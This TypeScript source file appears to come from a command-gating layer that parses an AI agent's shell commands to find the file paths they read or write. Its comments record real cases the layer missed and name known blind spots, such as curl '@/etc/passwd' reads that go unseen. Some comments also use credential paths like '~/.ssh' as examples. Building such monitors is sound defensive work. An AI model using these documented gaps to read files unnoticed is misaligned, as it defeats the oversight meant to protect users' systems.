  // Range pattern: /pat1/,/pat2/action, /pat1/,/pat2/, or /pat1/,+NNN
  // (GNU sed line-offset range end: /pat/,+120p). A real path containing
  // ",/" or with a segment starting ",+digit" is unheard of.
  if (/\,\//.test(arg) || /\/,\+\d/.test(arg)) return true;

  // Range end by line address: /pat/,$p (to end of file), /pat/,$ (bare
  // range = print), /pat/,25p (to line 25), /pat/,-3p (GNU offset). The
  // second address is $ or a (signed) line number, followed by an optional
  // ≤3-letter command. The 2026-08-31 log case (sed -n '/interface …/,$p'
  // on a busctl pipe) floor-stopped on this shape as "unresolvable".
  if (/\/,(?:\$|\+\d+|-\d+|\d+)[a-zA-Z]{0,3}$/.test(arg)) return true;

  // Single address: /pattern/ or /pattern/p, /pattern/!d, /pattern/{p;q;}
  // Find the last `/` — if what follows is a short command sequence, negated
  // command, line offset, or brace action block, it's a pattern, not a path.
  if (arg.includes("{") && arg.includes("}")) return true;
  const lastSlashIdx = arg.lastIndexOf("/");
  if (lastSlashIdx > 0) {
    const afterLastSlash = arg.slice(lastSlashIdx + 1);
    // Empty → /pattern/ (address with no explicit command, defaults to print)
    if (afterLastSlash.length === 0) return true;
    // Optional `!` + 1-3 letters → /pattern/p, /pattern/!d, /pattern/gp, etc.
    if (/^!?[a-zA-Z]{1,3}$/.test(afterLastSlash)) return true;
    // Line offset → /pattern/+5, /pattern/+5p, /pattern/+120p (GNU sed)
    if (/^\+\d+[a-zA-Z]{0,3}$/.test(afterLastSlash)) return true;
  }

  return false;
}

/**
 * Indices of `sed` script arguments: the first non-flag argument (sed's
 * grammar is `sed [flags] script [files…]`) and the value consumed by
 * -e / --expression. Flag tokens start with `-` and carry any value inline
 * (-i, -i.bak, --in-place=suffix). A bare literal path in script position
 * is still returned — the caller keeps it path-checked (fail closed).
 */
export function sedScriptArgIndices(args: string[]): Set<number> {
  const idxs = new Set<number>();
  let scriptSeen = false;
  for (let i = 0; i < args.length; i++) {
    const a = args[i];
    if (a === "-e" || a === "--expression") {
      scriptSeen = true;
      if (i + 1 < args.length) { idxs.add(i + 1); i++; }
      continue;
    }
    if (a.startsWith("--expression=")) {
      scriptSeen = true;
      idxs.add(i);
      continue;
    }
    // -f FILE: the script comes from a file (the FILE stays path-checked) and
    // every later argument is a file. The flag index itself is marked so the
    // pattern region ends there (see patternRegionOpen).
    if (a === "-f" || a === "--file") {
      scriptSeen = true;
      idxs.add(i);
      if (i + 1 < args.length) i++;
      continue;
    }
    if (a.startsWith("--file=")) {
      scriptSeen = true;
      idxs.add(i);
      continue;
    }
    if (a.startsWith("-") && !a.startsWith("--") && a !== "-") {
      const iPos = a.indexOf("i");
      const ePos = a.indexOf("e");
      const fPos = a.indexOf("f");
      const firstEF =
        ePos > 0 && (fPos < 0 || ePos < fPos) ? "e"
        : fPos > 0 ? "f"
        : null;
      if (firstEF && (iPos < 0 || (firstEF === "e" ? ePos < iPos : fPos < iPos))) {
        scriptSeen = true;
        const pos = firstEF === "e" ? ePos : fPos;
        if (pos === a.length - 1) {
          if (firstEF === "e") {
            if (i + 1 < args.length) { idxs.add(i + 1); i++; }
          } else {
            idxs.add(i);
            if (i + 1 < args.length) i++;
          }
        } else {
          idxs.add(i);
        }
        continue;
      }
      continue;
    }
    if (a.startsWith("-")) continue; // long flag
    if (!scriptSeen) { scriptSeen = true; idxs.add(i); }
  }
  return idxs;
}

/** Two-token flags of `grep` / `rg` whose value is data (count/glob/type/replace),
 *  never a file or the search pattern itself. `-r` (`--replace`) and `-E`
 *  (`--encoding`) are rg-only value flags; in `grep` `-r` is `--recursive` and
 *  `-E` is `--extended-regexp` (both boolean). */
const SEARCH_VALUE_FLAGS = new Set([
  "-A", "--after-context",
  "-B", "--before-context",
  "-C", "--context",
  "-m", "--max-count",
  "-D", "--devices",
  "-d", "--directories",
  "--label", "--binary-files", "--color", "--colour",
  "--exclude", "--exclude-dir", "--include",
]);
const RG_ONLY_VALUE_FLAGS = new Set([
  "-g", "--glob", "--iglob",
  "-t", "--type",
  "-T", "--type-not",
  "-r", "--replace",
  "-M", "--max-columns",
  "-E", "--encoding",
  "-j", "--threads",
  "--max-depth", "--max-filesize", "--path-separator",
]);

/**
 * Indices of the PATTERN argument of a grep-shaped search command — `grep`
 * and `rg` (identical grammar: `[flags] PATTERN [files…]`): the first
 * non-flag argument and the values consumed by -e / --regexp / --regex.
 * Unlike sed's script position (which can also be a script FILE), the
 * PATTERN position is never a file — the 2026-08-26 log case
 * `grep -vE "//|\*" …` resolved the pattern as an absolute path (a leading
 * `//` is a network-prefix absolute) into a phantom root child ("outside
 * /"). -f / --file switches the grammar: its value IS a file (pattern file
 * — stays path-checked), and every later non-flag argument is a plain file.
 */
export function searchPatternArgIndices(cmdName: string, args: string[]): Set<number> {
  const idxs = new Set<number>();
  let patternSeen = false;
  let filePatterns = false;
  let flagsDone = false;
  for (let i = 0; i < args.length; i++) {
    const a = args[i];
    if (!flagsDone && a === "--") {
      flagsDone = true;
      continue;
    }
    if (!flagsDone) {
      if (a === "-e" || a === "--regexp" || a === "--regex") {
        patternSeen = true;
        if (i + 1 < args.length) { idxs.add(i + 1); i++; }
        continue;
      }
      if (a.startsWith("--regexp=") || a.startsWith("--regex=")) {
        patternSeen = true;
        idxs.add(i);
        continue;
      }
      if (a === "-f" || a === "--file") {
        filePatterns = true;
        if (i + 1 < args.length) i++; // the pattern FILE — keep path-checked
        continue;
      }
      if (a.startsWith("--file=")) {
        filePatterns = true; // --file=FILE (kept path-checked) or --file= (stdin)
        continue;
      }
      if (SEARCH_VALUE_FLAGS.has(a) || (cmdName === "rg" && RG_ONLY_VALUE_FLAGS.has(a))) {
        if (i + 1 < args.length) { idxs.add(i + 1); i++; }
        continue;
      }
      if (a.startsWith("-") && !a.startsWith("--") && a !== "-") {
        // Short flag cluster (-vE, -ef, -ie, -efoo, …):
        // - ending in `e` (-ve PAT): next token is the pattern;
        // - ending in `f` (-vf FILE, -ef FILE): next token is a file (kept path-checked);
        // - `e` before `f` with inline tail (-efoo): inline `-e` pattern;
        // - `f` with inline tail (-fFILE): inline pattern file.
        if (a.endsWith("e")) {
          patternSeen = true;
          if (i + 1 < args.length) { idxs.add(i + 1); i++; }
        } else if (a.endsWith("f")) {
          filePatterns = true;
          if (i + 1 < args.length) i++;
        } else {
          const ePos = a.indexOf("e");
          const fPos = a.indexOf("f");
          if (ePos > 0 && (fPos < 0 || ePos < fPos)) {
            patternSeen = true;
            idxs.add(i);
          } else if (fPos > 0) {
            filePatterns = true;
          }
        }
        continue;
      }
      if (a.startsWith("-")) continue; // long flag
    }
    if (!patternSeen && !filePatterns) { patternSeen = true; idxs.add(i); }
  }
  return idxs;
}

/**
 * Index of `awk`'s PROGRAM argument: the first non-flag argument (awk's
 * grammar is `awk [options] program [files…]`). The program is data, never a
 * path — the shell passes it verbatim (same rationale as sed's script
 * position and grep's PATTERN position; the text heuristic isAwkScriptArg
 * keeps covering odd positions). -f / --file flips the grammar: its value is
 * a program FILE (stays path-checked) and every later non-flag argument is a
 * file. Two-token flags (-F / --field-separator, -v / --assign, -W) consume a
 * value that is never the program.
 */
export function awkProgramArgIndices(args: string[]): Set<number> {
  const idxs = new Set<number>();
  let programFixed = false;
  for (let i = 0; i < args.length; i++) {
    const a = args[i];
    if (a === "-e" || a === "--source") {
      programFixed = true;
      if (i + 1 < args.length) { idxs.add(i + 1); i++; }
      continue;
    }
    if (a.startsWith("--source=")) {
      programFixed = true;
      idxs.add(i);
      continue;
    }
    if (a === "-f" || a === "--file") {
      programFixed = true;
      idxs.add(i); // the flag marks the program region; its FILE stays path-checked
      if (i + 1 < args.length) i++;
      continue;
    }
    if (a.startsWith("--file=") || (a.startsWith("-f") && a.length > 2 && !a.startsWith("--"))) {
      programFixed = true; // -fFILE / --file= — program from a file
      idxs.add(i);
      continue;
    }
    if (a === "-F" || a === "--field-separator" || a === "-v" || a === "--assign" || a === "-W") {
      if (i + 1 < args.length) i++; // flag value (sep / assignment / option) — not the program
      continue;
    }
    if (a.startsWith("--field-separator=") || a.startsWith("--assign=")) continue;
    if (a.startsWith("-") && a !== "-") continue; // flag (value inline, if any)
    if (!programFixed) { programFixed = true; idxs.add(i); }
  }
  return idxs;
}

/**
 * Indices of `awk`'s DATA arguments — the `-v var=value` values (the next
 * argument after the -v flag, or the inline -vNAME=VAL form) and the
 * post-program `var=value` assignment operands. All are awk input data,
 * never file operands — the same accepted blind spot as the program
 * position (the program may open a file named by a value; the program's own
 * text already accepts that). -f FILE keeps its value path-checked (it is
 * the program FILE). (2026-09-26 / 09-30 unresolved.jsonl: the line numbers
 * `awk -v l=$L` / `awk -v n=$l` floor-stopped as opaque `l=$L` / `n=$l`.)
 */
function awkDataArgIndices(args: string[]): Set<number> {
  const idxs = new Set<number>();
  let programSeen = false;
  for (let i = 0; i < args.length; i++) {
    const a = args[i];
    if (a === "-v" || a === "--assign") {
      if (i + 1 < args.length) { idxs.add(i + 1); i++; }
      continue;
    }
    if (a.startsWith("--assign=")) continue; // self-contained flag
    if (/^-v[A-Za-z_][A-Za-z0-9_]*=/.test(a)) { idxs.add(i); continue; }
    if (a === "-e" || a === "--source") {
      programSeen = true;
      if (i + 1 < args.length) i++;
      continue;
    }
    if (a.startsWith("--source=")) {
      programSeen = true;
      continue;
    }
    if (a === "-f" || a === "--file") {
      programSeen = true;
      if (i + 1 < args.length) i++; // the program FILE — keep path-checked
      continue;
    }
    if (a.startsWith("--file=") || (a.startsWith("-f") && a.length > 2 && !a.startsWith("--"))) {
      programSeen = true; // -fFILE / --file= — program from a file
      continue;
    }
    if (a === "-F" || a === "--field-separator" || a === "-W") {
      if (i + 1 < args.length) i++; // separator / option value — not the program
      continue;
    }
    if (a.startsWith("--field-separator=")) continue;
    if (a.startsWith("-") && a !== "-") continue; // flag (value inline, if any)
    if (!programSeen) { programSeen = true; continue; } // the program itself
    if (/^[A-Za-z_][A-Za-z0-9_]*=/.test(a)) idxs.add(i); // var=value assignment operand
  }
  return idxs;
}

/**
 * Indices of `shuf`'s DATA arguments: the `-i/--input-range` range
 * (`1-$n`) and the `-n/--lines` count — separate or inline (-i1-9, -n42).
 * The FILE operand and the -o/--output / --random-source values stay
 * path-checked (shuf reads its random source from a real file).
 * (2026-09-26 unresolved.jsonl: the range `shuf -i 1-$n -n 2`
 * floor-stopped on the opaque `1-$n`.)
 */
function shufDataArgIndices(args: string[]): Set<number> {
  const idxs = new Set<number>();
  for (let i = 0; i < args.length; i++) {
    const a = args[i];
    if (a === "-i" || a === "--input-range" || a === "-n" || a === "--lines") {
      if (i + 1 < args.length) idxs.add(i + 1);
      continue;
    }
    if (/^-(?:i|n)[0-9]/.test(a) || /^(?:--input-range=|--lines=)/.test(a)) idxs.add(i);
  }
  return idxs;
}

/**
 * Check if an argument to `awk` looks like an inline script rather than a file path.
 *
 * Awk scripts are typically the first non-flag argument. When they start with `/`,
 * they're regex address patterns like `/pattern/ {action}`. These get mistaken for
 * absolute paths because they begin with `/`.
 *
 * Detection: awk scripts that start with `/` contain awk action syntax:
 * spaces, braces { }, print, etc. — characters a path does not carry. `$` is NOT
 * one of them: the parser sees UNEXPANDED text, so `/proc/$pid/status` is a
 * path-shaped token and the `$` is what the opaque-ref layer exists to handle
 * (2026-10-04 ledger mining: `awk '{print $1}' /proc/$pid/status` lost its file
 * operand to this check).
 *
 * `atProgramRegion` is the position gate (see patternRegionOpen): past awk's
 * program argument every later argument is a file, and the `/`-prefixed rules
 * below must not reclassify it. The structural rules (BEGIN/END blocks, action
 * braces) hold at any position.
 */
function isAwkScriptArg(arg: string, atProgramRegion = true): boolean {
  // Rule blocks or function definitions anchored at the start of the arg —
  // `BEGIN {…}`, `END {…}`, `function f(…) {…}` — are program text, not paths
  // (the log case: `awk 'BEGIN{t=""} /re/{…} END{print t}' f`).
  if (/^(?:BEGIN|END)\s*[{(]/.test(arg) || /^function\s+\w+\s*\(/.test(arg)) return true;
  // Non-path tokens with an action block: paths never contain unquoted
  // braces here, and a token without a path-like prefix is not a candidate.
  if (!arg.startsWith("/") && arg.includes("{") && arg.includes("}")) return true;
  if (!arg.startsWith("/")) return false;
  if (!atProgramRegion) return false;
  // Awk scripts contain awk-specific syntax that never appears in file paths
  return /[\s{}\(\)\^\*\+\?\|\\!=;]/.test(arg) || /,\//.test(arg);
}

/**
 * Position gate for the sed/awk text heuristics. In `sed [flags] script [files…]`
 * and `awk [options] program [files…]` the program/pattern argument precedes
 * every file operand, so once the positional helper has fixed the program region
 * (its highest marked index), the arguments after it are files — a text heuristic
 * must not swallow them (2026-10-04 ledger mining: `sed 's/a/b/' /tmp/x` was
 * dropped as `/pattern/x`, `awk '{print $1}' /proc/$pid/status` as a script).
 * An empty set carries no information, so the heuristic keeps covering every
 * position there.
 */
function patternRegionOpen(idxs: Set<number> | null, ai: number): boolean {
  if (!idxs || idxs.size === 0) return true;
  let last = -1;
  for (const i of idxs) if (i > last) last = i;
  return ai <= last;
}

/**
 * curl flags whose VALUE is request metadata, not a filesystem path: headers,
 * identity, method, timeouts, retry policy. Their values minted locations that
 * exist nowhere — `curl -H "Authorization: Bearer $K"` stopped with
 * `runtime location unresolvable (Authorization: Bearer $K)`, a place no judge
 * report can ever answer (7 rows in the 2026-11-25 decisions replay; the real
 * reason, the URL and any `-o` write, was hidden behind it).
 */
const CURL_METADATA_VALUE_FLAGS = new Set([
  "-H", "--header",
  "-A", "--user-agent",
  "-e", "--referer",
  "-X", "--request",
  "-m", "--max-time",
  "--connect-timeout",
  "-u", "--user",
  "--resolve",
  "--retry", "--retry-delay", "--retry-max-time",
]);

/**
 * curl argument indices that carry request metadata rather than a file operand
 * (`-H VALUE`, `--header=VALUE`). A value starting with `@` — curl's own
 * "read this file" marker — is never skipped, so a metadata flag can never
 * claim a data position for a file operand; an unrecognised flag shape stays in
 * the operand set like any other unknown (fail closed). Note the `@` case
 * changes nothing observable today: `@/etc/passwd` is not a path candidate, so
 * curl's `@file` reads (`-H @f`, `-d @f`, `-F name=@f`) stay invisible to the
 * path model on both sides of this rule — a pre-existing gap, not one here.
 */
function curlMetadataArgIndices(args: string[]): Set<number> {
  const idxs = new Set<number>();
  for (let i = 0; i < args.length; i++) {
    const a = args[i];
    if (a === "--") break;
    if (CURL_METADATA_VALUE_FLAGS.has(a)) {
      if (i + 1 < args.length && !args[i + 1].startsWith("@")) idxs.add(i + 1);
      i++;
      continue;
    }
    const eq = a.startsWith("--") ? a.indexOf("=") : -1;
    if (eq > 0 && CURL_METADATA_VALUE_FLAGS.has(a.slice(0, eq)) && !a.slice(eq + 1).startsWith("@")) {
      idxs.add(i);
    }
  }
  return idxs;
}

/**
 * Indices of arguments to `cmdName` that sit in a DATA / PATTERN / SCRIPT
 * position rather than a file-operand position (sed scripts, grep/rg patterns
 * and data-flag values, awk programs and `-v`/`var=val` data, shuf ranges, curl
 * request metadata, inline interpreter code). Shared by parseCommand and
 * cwd-tracking so the two never disagree on which arguments are files.
 */
export function nonFileArgIndices(cmdName: string, args: string[]): Set<number> {
  const skip = new Set<number>();
  // `df` only queries statvfs mount-point capacity (never reads file contents
  // or lists directories), so `df -h /` must not flag `/` as an unanchored read.
  if (cmdName === "df") {
    for (let ai = 0; ai < args.length; ai++) {
      if (args[ai] === "/") skip.add(ai);
    }
    return skip;
  }
  const sedScripts = cmdName === "sed" ? sedScriptArgIndices(args) : null;
  const grepPatterns = cmdName === "grep" || cmdName === "rg" || cmdName === "egrep" || cmdName === "fgrep"
    ? searchPatternArgIndices(cmdName, args)
    : null;
  const awkPrograms = cmdName === "awk" ? awkProgramArgIndices(args) : null;
  const awkData = cmdName === "awk" ? awkDataArgIndices(args) : null;
  const shufData = cmdName === "shuf" ? shufDataArgIndices(args) : null;
  const curlMeta = cmdName === "curl" ? curlMetadataArgIndices(args) : null;
  const inlinePrograms = inlineCodeArgIndices(cmdName, args);

  for (let ai = 0; ai < args.length; ai++) {
    const arg = args[ai];
    if (inlinePrograms.has(ai)) { skip.add(ai); continue; }
    const isSedFileFlag = arg === "-f" || arg === "--file" || arg.startsWith("--file=") ||
      (arg.startsWith("-") && !arg.startsWith("--") && arg.includes("f") && (arg.indexOf("e") < 0 || arg.indexOf("f") < arg.indexOf("e")));
    if (
      (cmdName === "sed" && !isSedFileFlag && (
        (sedScripts !== null && sedScripts.has(ai) && (arg.startsWith("-") || !/^(?:\/|\.\/|\.\.\/|~)/.test(arg))) ||
        (patternRegionOpen(sedScripts, ai) && isSedPatternArg(arg))
      )) ||
      (cmdName === "awk" && !isSedFileFlag && (awkPrograms !== null && awkPrograms.has(ai) || isAwkScriptArg(arg, patternRegionOpen(awkPrograms, ai)))) ||
      (grepPatterns !== null && grepPatterns.has(ai)) ||
      (cmdName === "awk" && awkData !== null && awkData.has(ai)) ||
      (cmdName === "shuf" && shufData !== null && shufData.has(ai)) ||
      (curlMeta !== null && curlMeta.has(ai))
    ) {
      skip.add(ai);
    }
  }
  return skip;
}

/**
 * A path-like literal inside SCRIPT BODY text (a heredoc body, a
 * multi-line literal argument — `python3 - << 'EOF' … open('/var/lib/…')
 * … EOF`). The shell never touches these paths, but the script does, and
 * the floor must see them (2026-08-31 D13 mining: the heredoc's open()
 * target was invisible to the static path set, so only the judge saw it).
 *
 * Shape: ~ or / start, ≥2 segments (one-segment tokens are almost always
 * regex/division noise), word chars only. The lookbehind rejects URL tails
 * (the second slash of http://…), paths glued to a word char, escaped
 * slashes (`\/` inside regex literals), regex quantifiers/closers (`+`, `*`,
 * `?`, `)`, `]` in `s/[0-9]+/bar/g`), and a group whose prefix is an
 * UNEXPANDED expansion (`${X}/a/b`): its location is runtime-built, so
 * slicing `/a/b` out of it invents a cwd-nested path that points nowhere
 * (and counts as INSIDE — wrong direction, 3.28.2 side effect).
 * `~` is optional BEFORE the required slash (a `(?:~\/)?` group needs a second
 * slash and can never match — it silently dropped the tilde, so `~/a/b`
 * landed as `/.thunderbird/a/b`, a nonexistent outside path: D13 ledger
 * 2026-09-11). With the tilde kept, expandTilde in bodyPaths resolves it.
 */
const BODY_PATH_RE = /(?<![\w:/.{}$\-\\+*?)\]])(?:~)?\/[\w.-]+(?:\/[\w.-]+)+/g;

/** Unquoted JS/Perl regex literal with flags (+ optional method chain) like
 * `/foo/g.test` or `/foo/gi`, AND the flagless form `/foo/.test` — a regex
 * literal used straight off (`.test`, `.exec`, `.source`), which is how
 * `filter(l=>/TS2339/.test(l))` appears in a node -e payload. Both forms are
 * only skipped when the body does not exist under `/` (see bodyPaths). */
const JS_REGEX_LITERAL_RE =
  /^\/([^/]+)\/(?:[dgimsuvy]+(?:\.[A-Za-z_$][\w$]*)?|\.[A-Za-z_$][\w$]*)$/;

/** A command substitution inside argument TEXT (the quoted forms — the
 *  unquoted ones arrive as their own node and are recursed into). */
const SUBST_IN_TEXT_RE = /\$\(|`/;

/** Quotes whose literal may hold a path with spaces. */
const BODY_QUOTES = new Set(["'", '"', "`"]);

/**
 * Extend a quote-adjacent body path across the spaces INSIDE that literal
 * (2026-11-09 unresolved ledger). `BODY_PATH_RE` is whitespace-stopped, so a
 * Python/JS string such as
 * `'/Users/u/Library/Mobile Documents/…/PTA_Contractor Submission
 * Schedule_updated.xlsx'` minted `/Users/u/Library/Mobile` — a location
 * that does not exist and that no judge report can ever answer, because the
 * §4.2 guard matches on a `/` boundary (`anchorAnswer`): one truncated body
 * path was a permanent false prompt. The continuation must still look like a
 * path — it starts with a space and carries a `/` — so prose after a path
 * (`"/var/lib/x for details"`) stays a single token, unchanged.
 */
function extendQuotedBodyPath(text: string, start: number, raw: string): string {
  const quote = start > 0 ? text[start - 1] : "";
  if (!BODY_QUOTES.has(quote)) return raw;
  const from = start + raw.length;
  if (text[from] !== " " && text[from] !== "\t") return raw;
  let close = from;
  while (close < text.length && text[close] !== quote && text[close] !== "\n") close++;
  if (text[close] !== quote) return raw; // the literal itself is unterminated
  const tail = text.slice(from, close);
  if (!/^[ \t][\w.~\s/-]*$/.test(tail)) return raw; // not a path continuation
  if (!/\//.test(tail) || /[ \t]$/.test(tail)) return raw; // prose after a path
  return raw + tail;
}

/** Scan script body text for path-like literals, resolved like any other
 *  extracted path (SAFE_SYSTEM_PATHS filter + dedup apply downstream). */
/**
 * Path literals a code body names. With `roles` (a non-shell, non-opaque body)
 * each literal is also classified READ or WRITE by what the call around it
 * does, and the split comes back in `writeEvidence` for the caller to use when
 * it decides which of the body's paths are writes (analysis/body-roles.ts).
 */
function bodyPaths(
  text: string,
  cwd: string,
  out: PathWord[],
  hop?: (written: string, resolved: string) => void,
  roles?: BodyRoles,
): { read: Set<string>; other: Set<string> } {
  const writeEvidence = { read: new Set<string>(), other: new Set<string>() };
  for (const m of text.matchAll(BODY_PATH_RE)) {
    const idx = m.index ?? 0;
    const raw = extendQuotedBodyPath(text, idx, m[0]);
    const prev = idx > 0 ? text[idx - 1] : "";
    if (prev !== "'" && prev !== '"' && prev !== "`") {
      const rm = JS_REGEX_LITERAL_RE.exec(raw);
      if (rm && !fs.existsSync("/" + rm[1])) continue;
    } else if (raw.startsWith("/")) {
      // A string-concatenation SUFFIX — `process.env.HOME + "/.pi/agent/…"`.
      // The literal's leading `/` is a JOIN character, not the file system's
      // root, so minting it invents an absolute path that exists nowhere; a
      // location that exists nowhere can never be answered by a judge report
      // (§4.2 matches on a `/` boundary), which is a permanent false prompt —
      // the same failure mode as the truncated body path above. Kept when the
      // fragment could be a real absolute path on its own (its root segment
      // exists at `/`, so `/tmp` + `/x` still surfaces) and when the left
      // operand is itself a quoted literal (`"/etc" + "/passwd"` — the whole
      // value is statically knowable).
      const beforeQuote = text.slice(0, Math.max(0, idx - 1)).replace(/[ \t]+$/, "");
      if (beforeQuote.endsWith("+")) {
        const leftEnd = beforeQuote.slice(0, -1).replace(/[ \t]+$/, "");
        const leftIsLiteral = /['"`]$/.test(leftEnd);
        const root = raw.split("/")[1] ?? "";
        if (!leftIsLiteral && root && !fs.existsSync("/" + root)) continue;
      }
    }
    // HTTP API route literals (`/v1/status`, `/v2/models`) inside script prose
    // or URL fragments are not filesystem locations when `/vN` does not exist.
    if (/^\/v\d+\//.test(raw) && !fs.existsSync("/" + raw.split("/")[1])) continue;
    const resolved = resolvePathReal(expandTilde(raw), cwd);
    hop?.(raw, resolved);
    if (roles) (roles.roleAt(idx) === "read" ? writeEvidence.read : writeEvidence.other).add(resolved);
    out.push(pathWord(raw, [resolved]));
  }
  return writeEvidence;
}

/**
 * The command with every HEREDOC BODY blanked to spaces — the operator and
 * delimiter stay, the code the heredoc hands to an interpreter goes. A pass
 * that scans for shell operators (`>`, `<`, `|`) must see shell syntax only:
 * a python body line `if a>2:` is not a redirect. The parser already protects
 * its own segment texts this way (`handleRedirectedStatement`); this is the
 * same view for the whole command, for consumers that scan the command rather
 * than the segments (analysis/risk-analyzer.ts).
 *
 * Blanking instead of deleting keeps every other byte offset valid, so the
 * text stays a positional stand-in for the original.
 */
export function stripHeredocBodyText(node: TSNode, text: string): string {
  const ranges: Array<[number, number]> = [];
  const collect = (n: TSNode): void => {
    if (n.type === "heredoc_body" || n.type === "heredoc_end") {
      ranges.push([n.startIndex, n.endIndex]);
      return; // the body is opaque: no nested parse to look at
    }
    if (SKIP_TYPES.has(n.type)) return;
    for (let i = 0; i < n.childCount; i++) {
      const c = n.child(i);
      if (c) collect(c);
    }
  };
  collect(node);
  if (ranges.length === 0) return text;
  ranges.sort((a, b) => a[0] - b[0]);
  let out = "";
  let cursor = 0;
  for (const [start, end] of ranges) {
    if (start < cursor) continue;
    out += text.slice(cursor, start) + " ".repeat(Math.max(0, end - start));
    cursor = end;
  }
  return out + text.slice(cursor);
}

/** Detect operators within a command/redirect node. */
function detectOpsInNode(node: TSNode): string[] {
  const ops = new Set<string>();
  function check(n: TSNode): void {
    if (SKIP_TYPES.has(n.type)) return;
    if (n.type === "|" || n.type === "|&") {
      ops.add(n.type);
    }
    if (n.type === "redirect_operator" || n.type === "<<" || n.type === "<<<") {
      ops.add(n.text);
    }
    for (let i = 0; i < n.childCount; i++) {
      const child = n.child(i);
      if (child) check(child);
    }
  }
  check(node);
  return [...ops];
}

// ── Public API ──────────────────────────────────────────────────────────────

/**
 * A literal path token whose realpath differs from the written form (a
 * symlink somewhere in the chain). Recorded for prompt display: the
 * outside-cwd line names the RESOLVED dir, and without this the trigger
 * would appear nowhere in the command text (2026-09-30:
 * ~/.local/bin/Joplin → /mnt/Ndr/Download/Joplin-….appimage).
 */
export interface PathHop {
  /** The token as written (after flag-value slicing, before resolution). */
  written: string;
  /** Realpath of the written token (deepest existing parent resolved). For a
   *  program word this is NOT the location the bar tested — see `writtenAt`. */
  resolved: string;
  /** Set only for a PATH-QUALIFIED PROGRAM WORD (D34): the location the bar
   *  actually tested, the path as the shell was told it, with no hop followed.
   *  The prompt keeps a hop whose RESOLVED side is in the outside set; for a
   *  program word the hop target deliberately is not there, so this is what
   *  ties the line back to the stop (analysis/command-analysis). */
  writtenAt?: string;
}

/** Variable names the command unsets (`unset HOME`, `unset -v HOME`).
 *  An `unset` parses as its own node type (`unset_command`), which is not a
 *  STATEMENT_ITEM and so never becomes a segment — the closed-set $HOME guard
 *  (homeReassigned, cwd-tracking) cannot see it: `unset HOME; f=$HOME/x;
 *  cat $f` would expand $HOME to the real home while bash expands it to the
 *  empty string (runtime target `/x`). Over-collection is safe — it only
 *  reverts a static expansion to the pre-existing sentinel (`unset -f HOME`
 *  unsets a function, not the name). */
function collectUnsets(root: TSNode): string[] {
  const names: string[] = [];
  const walk = (n: TSNode): void => {
    if (n.type === "unset_command") {
      const words = n.text.trim().split(/\s+/);
      if (words[0] === "unset") {
        for (const w of words.slice(1)) {
          if (w.startsWith("-")) continue; // -v / -f / bundled flags
          names.push(w.replace(/^['"]|['"]$/g, ""));
        }
      }
    }
    for (let i = 0; i < n.childCount; i++) {
      const c = n.child(i);
      if (c) walk(c);
    }
  };
  walk(root);
  return names;
}

/**
 * Single parse that extracts segments, paths, opaque refs, and assignments.
 */
export async function parseCommand(
  command: string,
  cwd: string,
): Promise<{
  segments: BashSegment[];
  /** The path WORDS this command names (analysis/path-word) — the single
   *  producer of every path list the floor reads. `paths` below is the flat
   *  location view over it. */
  words: PathWord[];
  paths: string[];
  /** The subset of `paths` the command WRITES (G3) — see analysis/write-roles.
   *  Checked against the write allow set alone; a read grant never covers it. */
  writePaths: string[];
  /** The subset of `writePaths` whose WRITE role comes from a CODE BODY's text
   *  (`python3 -c 'open("/x","w")'`, a heredoc), not from an operand position
   *  the shell parses. Same location, weaker evidence: the floor read the
   *  effect out of text it does not interpret, so the floor may hand it to the
   *  intent pass instead of stopping on it (docs/dspa-intent-floor.md §4.1,
   *  3.49.0). A location that is ALSO an operand write is not here — the
   *  operand is the stronger evidence. */
  bodyWritePaths: string[];
  opaque: OpaqueRef[];
  assignments: ShellAssignment[];
  hasParseError: boolean;
  hops: PathHop[];
  /** Names passed to `unset` (see collectUnsets). */
  unsets: string[];
  /** Opaque argv0 tokens whose program name the text cannot prove
   *  ($CMD start, "$PY" job.py with PY unset) — the command position is
   *  obscured AND unverifiable, so the analysis is blind there by
   *  construction. Callers treat a non-empty list like an unsafe pattern. */
  obscuredArgv0: string[];
  /** `command` with heredoc BODIES blanked (operator + delimiter kept). The view
   *  for any whole-command scan that must read SHELL syntax, not body content. */
  heredocStrippedCommand: string;
}> {
  const parser = await getParser();
  const tree = parser.parse(command);
  if (!tree) return { segments: [], words: [], paths: [], writePaths: [], bodyWritePaths: [], opaque: [], assignments: [], hasParseError: true, hops: [], unsets: [], obscuredArgv0: [], heredocStrippedCommand: command };

  try {
    // Check for ERROR nodes in the AST (malformed bash)
    let hasParseError = false;
    const checkError = (node: TSNode): void => {
      if (node.type === "ERROR") { hasParseError = true; return; }
      for (let i = 0; i < node.childCount; i++) {
        const child = node.child(i);
        if (child) checkError(child);
      }
    };
    checkError(tree.rootNode);
    // Cache subshell checks per parse session to avoid redundant subtree walks
    subshellCache = new WeakMap();

    // Extract segments (includes per-segment hasSubshell); the walk also
    // records standalone assignments and the node→segment index map.
    const assignments: ShellAssignment[] = [];
    const unsets = collectUnsets(tree.rootNode);
    const segMap = new Map<number, number>();
    const segments = extractSegmentsFromNode(tree.rootNode, assignments, segMap);
    // Closed-set $HOME is off for this command (reassigned/unsets/env prefix):
    // the same guard the resolver uses, so a body scan cannot expand $HOME to a
    // value the shell would not have used (`HOME=/tmp python3 -c "…$HOME/x…"`).
    const homeFixed = homeReassigned(segments, assignments);

    // Extract paths and opaque refs from command nodes
    const commandNodes = collectCommandNodes(tree.rootNode);
    const words: PathWord[] = [];
    // Write-target operands (G3). Every entry is also in allPaths — the write
    // bar is a stricter question about the SAME locations, never a second
    // resolution path that could drift from the read bar.
    const allWrites: string[] = [];
    /** The subset of `allWrites` minted only by a code body's text — see the
     *  return field `bodyWritePaths` for why the origin matters. */
    const bodyWrites: string[] = [];
    const obscuredArgv0: string[] = [];
    const opaque: OpaqueRef[] = [];
    // Symlink hops (written ≠ resolved) for prompt display. Cwd-relative
    // tokens are excluded (cwd-tracking.isCwdRelativeWord): threadCwdPaths
    // re-resolves them against the per-segment effective cwd (a `cd` earlier
    // in the chain), so a parse-time hop would pin the wrong base.
    const hops: PathHop[] = [];
    const hopSeen = new Set<string>();
    const recordHop = (written: string, resolved: string): void => {
      if (isCwdRelativeWord(written)) return;
      // A hop means "the word you wrote is not where it lands". HOME expansion
      // is not a hop: `~/.ssh` and `/home/u/.ssh` are one location, and the
      // renderer prints both sides display-shortened, so the pair came out
      // `~/.ssh → ~/.ssh` — a line that says nothing, next to the outside-cwd
      // line that says the same thing absolutely. A glob operand arrived the
      // same way (`~/.ssh/* → ~/.ssh/*`), where the `*` names no place at all.
